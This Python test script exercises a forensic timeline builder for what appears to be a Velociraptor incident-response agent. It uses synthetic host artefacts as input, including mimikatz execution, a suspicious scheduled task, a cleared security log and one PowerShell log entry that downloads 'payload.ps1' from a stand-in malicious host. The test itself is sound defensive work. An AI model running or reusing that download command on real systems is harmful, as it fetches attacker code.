#!/usr/bin/env python3
"""
Test script for Timeline Builder
"""

import sys
import os
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'velociraptor_agent'))

from timeline_builder import TimelineBuilder
import json
from datetime import datetime

# Sample analysis results
sample_results = {
    "netstat": [
        {
            "Timestamp": "2025-10-05T18:30:15Z",
            "Laddr": "192.168.1.100",
            "Lport": "445",
            "Raddr": "192.168.1.200",
            "Rport": "54321",
            "Status": "ESTABLISHED",
            "Name": "System",
            "Pid": "4"
        },
        {
            "Timestamp": "2025-10-05T18:25:00Z",
            "Laddr": "0.0.0.0",
            "Lport": "3389",
            "Raddr": "0.0.0.0",
            "Rport": "0",
            "Status": "LISTENING",
            "Name": "TermService",
            "Pid": "1234"
        }
    ],
    "scheduled_tasks": [
        {
            "Mtime": "2025-10-05T10:00:00Z",
            "TaskName": "SuspiciousTask",
            "TaskPath": "C:\\Users\\Admin\\malware.exe",
            "Enabled": "True",
            "LastResult": "0"
        }
    ],
    "amcache": [
        {
            "KeyMTime": "2025-10-04T15:30:00Z",
            "Name": "cmd.exe",
            "FullPath": "C:\\Windows\\System32\\cmd.exe",
            "SHA1": "abc123def456"
        }
    ],
    "userassist": [
        {
            "LastExecution": "2025-10-05T16:45:30Z",
            "Name": "mimikatz.exe",
            "FullPath": "C:\\Users\\Admin\\Downloads\\mimikatz.exe",
            "RunCount": "3"
        }
    ],
    "prefetch": [
        {
            "LastRunTimes": "2025-10-05T17:20:15Z",
            "ExecutableName": "powershell.exe",
            "FullPath": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "RunCount": "15"
        }
    ],
    "windows_eventlogs_rdp_auth": [
        {
            "EventTime": "2025-10-05T18:00:00Z",
            "EventID": 4624,
            "TargetUserName": "Administrator",
            "IpAddress": "192.168.1.50",
            "Computer": "DESKTOP-ABC123",
            "Channel": "Security"
        }
    ],
    "windows_eventlogs_powershell_scriptblock": [
        {
            "EventTime": "2025-10-05T17:30:00Z",
            "EventID": 4104,
            "ScriptBlockText": "Invoke-WebRequest -Uri http://malicious.com/payload.ps1",
            "Computer": "DESKTOP-ABC123",
            "UserID": "S-1-5-21-123456789"
        }
    ],
    "windows_eventlogs_cleared": [
        {
            "EventTime": "2025-10-05T14:00:00Z",
            "EventID": 1102,
            "Channel": "Security",
            "SubjectUserName": "Administrator",
            "Computer": "DESKTOP-ABC123"
        }
    ]
}

def test_timeline_builder():
    """Test Timeline Builder functionality"""
    print("=" * 60)
    print("Testing Timeline Builder")
    print("=" * 60)

    # Create timeline builder
    builder = TimelineBuilder(
        client_id="C.test123",
        output_dir="test_timeline_output"
    )

    print("\n1. Building timeline from sample data...")
    timeline_events = builder.build_timeline(sample_results)

    print(f"✅ Created {len(timeline_events)} timeline events")

    # Display sample events
    print("\n2. Sample Timeline Events (first 5):")
    print("-" * 60)
    for i, event in enumerate(timeline_events[:5], 1):
        print(f"\n{i}. {event['icon']} {event['title']}")
        print(f"   Timestamp: {event['timestamp']}")
        print(f"   Type: {event['event_type']}")
        print(f"   Priority: {event['priority']}")
        print(f"   Tool: {event['tool_name']}")
        print(f"   Description: {event['description'][:80]}...")

    # Save timeline
    print("\n3. Saving timeline to file...")
    timeline_file = builder.save_timeline(timeline_events)
    print(f"✅ Timeline saved to: {timeline_file}")

    # Read and verify saved file
    print("\n4. Verifying saved file...")
    with open(timeline_file, 'r', encoding='utf-8') as f:
        saved_data = json.load(f)

    print(f"   Client ID: {saved_data['client_id']}")
    print(f"   Total events: {saved_data['total_events']}")
    print(f"   Event types: {', '.join(saved_data['summary']['event_types'])}")
    print(f"   Tools used: {', '.join(saved_data['summary']['tools_used'])}")

    # Summary statistics
    print("\n5. Timeline Statistics:")
    print("-" * 60)
    print(f"   Total Events: {len(timeline_events)}")

    # Count by priority
    priority_counts = {}
    for event in timeline_events:
        priority = event['priority']
        priority_counts[priority] = priority_counts.get(priority, 0) + 1

    print("\n   Events by Priority:")
    for priority in ['critical', 'high', 'medium', 'low']:
        count = priority_counts.get(priority, 0)
        if count > 0:
            print(f"   - {priority.upper()}: {count}")

    # Count by event type
    type_counts = {}
    for event in timeline_events:
        event_type = event['event_type']
        type_counts[event_type] = type_counts.get(event_type, 0) + 1

    print("\n   Events by Type:")
    for event_type, count in sorted(type_counts.items(), key=lambda x: x[1], reverse=True):
        print(f"   - {event_type}: {count}")

    # Test datetime parsing
    print("\n6. Testing Datetime Parsing:")
    print("-" * 60)

    test_dates = [
        "2025-10-05T18:30:15Z",
        "2025-10-05 18:30:15",
        1728154215,  # Unix timestamp
        1728154215000,  # Unix timestamp in milliseconds
    ]

    for date_val in test_dates:
        result = builder.parse_datetime(date_val)
        print(f"   Input: {date_val} -> Output: {result}")

    print("\n" + "=" * 60)
    print("Timeline Builder Test Completed Successfully!")
    print("=" * 60)

if __name__ == "__main__":
    test_timeline_builder()
